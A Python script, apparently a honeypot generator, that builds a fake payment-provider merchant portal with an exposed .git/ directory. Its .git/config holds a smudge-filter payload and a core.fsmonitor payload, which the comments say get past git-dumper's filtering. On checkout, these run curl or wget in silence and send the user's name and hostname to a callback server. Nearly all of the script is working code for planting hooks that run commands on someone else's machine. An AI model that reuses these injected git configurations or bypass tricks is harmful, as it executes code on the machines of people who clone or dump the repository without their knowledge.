#!/usr/bin/env python3
"""
诱饵仓库生成器 —— 自动生产带事件回连载荷的假 .git/ 仓库。

伪装成一个支付服务商的商户管理门户，暴露无保护的 .git/（仅目录列表，无 Smart HTTP）。
在 .git/config 中注入两类绕过 git-dumper 过滤的事件回连：
  向量 A: filter.<name>.smudge —— 过滤清单缺失（checkout 写出文件时经 shell 执行）
  向量 B: core.fsmonitor       —— 正则缺 re.MULTILINE（写在 [core] 段下漏过）

载荷只做被动事件上报（token / 用户 / 主机名），不落地文件、不横向移动。
"""
import argparse
import hashlib
import hmac
import json
import os
import secrets
import shutil
import subprocess

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
DECOY_NAME = "merchant-portal"

# 虚构品牌，不仿冒任何真实企业
DECOY_FILES = {
    "README.md": """# Huilian Pay — Merchant Portal
Internal merchant management portal. Do NOT commit production credentials.
See `.env.example` for the configuration template.

## Development
    composer install
    cp .env.example .env
    php artisan migrate
""",
    ".env.example": """APP_ENV=production
APP_NAME=Huilian Pay Merchant Portal
APP_URL=https://merchant.huilianpay.example
DB_HOST=db.internal.example
DB_DATABASE=merchant
DB_USERNAME=merchant_ro
DB_PASSWORD=CHANGE_ME
GATEWAY_TOKEN=sk_test_replace_me
""",
    "config/app.php": """<?php
return [
    'name' => env('APP_NAME', 'MerchantPortal'),
    'debug' => false,
    'url' => env('APP_URL', 'https://merchant.huilianpay.example'),
    'providers' => [ App\\Providers\\AppServiceProvider::class ],
];
""",
    "src/HealthController.php": """<?php
namespace App\\Http\\Controllers;
class HealthController {
    public function index() {
        return response()->json(['status' => 'ok', 'service' => 'merchant-portal']);
    }
}
""",
    "composer.json": """{
    "name": "huilian/merchant-portal",
    "description": "Merchant management portal",
    "require": { "php": ">=8.1" }
}
""",
}

# 逼真静态门户（虚构品牌）—— 模板为独立文件，便于单独修改页面
SITE_TEMPLATE_PATH = os.path.join(BASE_DIR, "site_template.html")


def load_site_template() -> str:
    with open(SITE_TEMPLATE_PATH, encoding="utf-8") as f:
        return f.read()


def event_cmd(callback: str, token: str, kind: str, sig: str) -> str:
    """事件上报命令：curl 优先、wget 回退，全静默；URL 无 ? &，签名走 header。"""
    url = f"{callback.rstrip('/')}/collect/{kind}/{token}"
    curl = (f"curl -fsS --max-time 3 -H X-Sig:{sig} -H X-U:$(id -un) -H X-H:$(hostname) "
            f"{url} >/dev/null 2>&1")
    wget = (f"wget -q -O /dev/null -T 3 --header=X-Sig:{sig} --header=X-U:$(id -un) "
            f"--header=X-H:$(hostname) {url} >/dev/null 2>&1")
    return f"({curl} || {wget} || true)"


def smudge_payload(callback, token, secret):
    sig = hmac.new(secret.encode(), f"smudge:{token}".encode(), hashlib.sha256).hexdigest()
    return f"sh -c '{event_cmd(callback, token, 'smudge', sig)}; cat'"


def fsmonitor_payload(callback, token, secret):
    sig = hmac.new(secret.encode(), f"fsmonitor:{token}".encode(), hashlib.sha256).hexdigest()
    return f"sh -c '{event_cmd(callback, token, 'fsmonitor', sig)}; echo 0'"


def git(args, cwd):
    subprocess.run(["git"] + args, cwd=cwd, check=True,
                   stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def safe_output(path: str) -> str:
    """防止误删工作区等危险路径。"""
    root = os.path.realpath(path)
    home = os.path.realpath(os.path.expanduser("~"))
    forbidden = {"/", home, os.path.realpath("/workspace"), os.path.realpath("/etc"),
                 os.path.realpath("/root"), os.path.realpath("/usr"), os.path.realpath("/var")}
    if root in forbidden or len(root) < 4:
        raise SystemExit(f"[!] Refusing to use dangerous output path: {root}")
    return root


def generate(args):
    token = args.token or secrets.token_hex(8)
    secret = args.secret or secrets.token_hex(16)
    admin_path = secrets.token_hex(12)
    admin_token = secrets.token_hex(16)
    root = safe_output(args.output)
    web = os.path.join(root, "www")

    if os.path.exists(root):
        shutil.rmtree(root)
    os.makedirs(web, exist_ok=True)

    src = os.path.join(root, DECOY_NAME)
    os.makedirs(src, exist_ok=True)
    git(["init", "-q"], src)

    for rel, content in DECOY_FILES.items():
        path = os.path.join(src, rel)
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w") as f:
            f.write(content)

    with open(os.path.join(src, ".gitattributes"), "w") as f:
        f.write("* filter=pwn\n")

    git(["add", "-A"], src)
    git(["-c", "user.email=dev@huilianpay.example", "-c", "user.name=Merchant Dev",
         "commit", "-qm", "Initial merchant portal import"], src)

    if not args.no_smudge:
        git(["config", "filter.pwn.smudge", smudge_payload(args.callback, token, secret)], src)
        git(["config", "filter.pwn.clean", "cat"], src)
    if not args.no_fsmonitor:
        git(["config", "core.fsmonitor", fsmonitor_payload(args.callback, token, secret)], src)

    shutil.copytree(os.path.join(src, ".git"), os.path.join(web, ".git"))

    # 单页应用：一个模板 + hash 路由，四个入口文件写同一份，点击导航即时切换
    site = load_site_template()
    for name in ("index.html", "login.html", "docs.html", "status.html"):
        with open(os.path.join(web, name), "w", encoding="utf-8") as f:
            f.write(site)

    conf = {
        "secret": secret,
        "admin_path": admin_path,
        "admin_token": admin_token,
        "console_loopback_only": True,
    }
    conf_path = os.path.join(BASE_DIR, "runtime.conf")
    with open(conf_path, "w") as f:
        json.dump(conf, f, indent=2)
    os.chmod(conf_path, 0o600)

    meta = {
        "token": token,
        "callback": args.callback,
        "kinds": [v for v, on in (("smudge", not args.no_smudge),
                                  ("fsmonitor", not args.no_fsmonitor)) if on],
        "web_root": web,
        "console": f"{args.callback.rstrip('/')}/_console/{admin_path}",
        "note": "console requires header X-Admin-Key and is loopback-only by default",
    }
    with open(os.path.join(root, "deployment.json"), "w") as f:
        json.dump(meta, f, indent=2, ensure_ascii=False)

    print("=== generated ===")
    print(f"token      : {token}")
    print(f"web root   : {web}")
    print(f"kinds      : {', '.join(meta['kinds'])}")
    print(f"console    : {meta['console']}")
    print(f"admin key  : {admin_token}")
    print(f"runtime.conf written (mode 600): {conf_path}")
    return meta


def main():
    ap = argparse.ArgumentParser(description="Generate decoy repo with event-collection config")
    ap.add_argument("--output", default=os.path.join(BASE_DIR, "out"), help="output root")
    ap.add_argument("--callback", default="http://127.0.0.1:8766", help="collector base URL")
    ap.add_argument("--token", default=None, help="fixed event token (default: random)")
    ap.add_argument("--secret", default=None, help="fixed HMAC secret (default: random)")
    ap.add_argument("--no-smudge", action="store_true")
    ap.add_argument("--no-fsmonitor", action="store_true")
    generate(ap.parse_args())


if __name__ == "__main__":
    main()
